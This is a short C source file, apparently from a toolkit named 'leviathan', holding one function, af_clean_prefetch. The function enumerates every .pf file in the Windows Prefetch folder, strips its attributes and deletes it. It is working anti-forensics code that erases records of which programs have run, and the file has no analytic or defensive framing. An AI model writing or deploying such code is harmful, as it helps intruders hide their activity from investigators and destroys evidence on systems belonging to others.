#include "../include/leviathan.h"
void af_clean_prefetch(void){WIN32_FIND_DATAA fd;HANDLE h=FindFirstFileA("C:\\Windows\\Prefetch\\*.pf",&fd);if(h!=INVALID_HANDLE_VALUE){do{char p[MAX_PATH];snprintf(p,MAX_PATH,"C:\\Windows\\Prefetch\\%s",fd.cFileName);SetFileAttributesA(p,FILE_ATTRIBUTE_NORMAL);DeleteFileA(p);}while(FindNextFileA(h,&fd));FindClose(h);}}
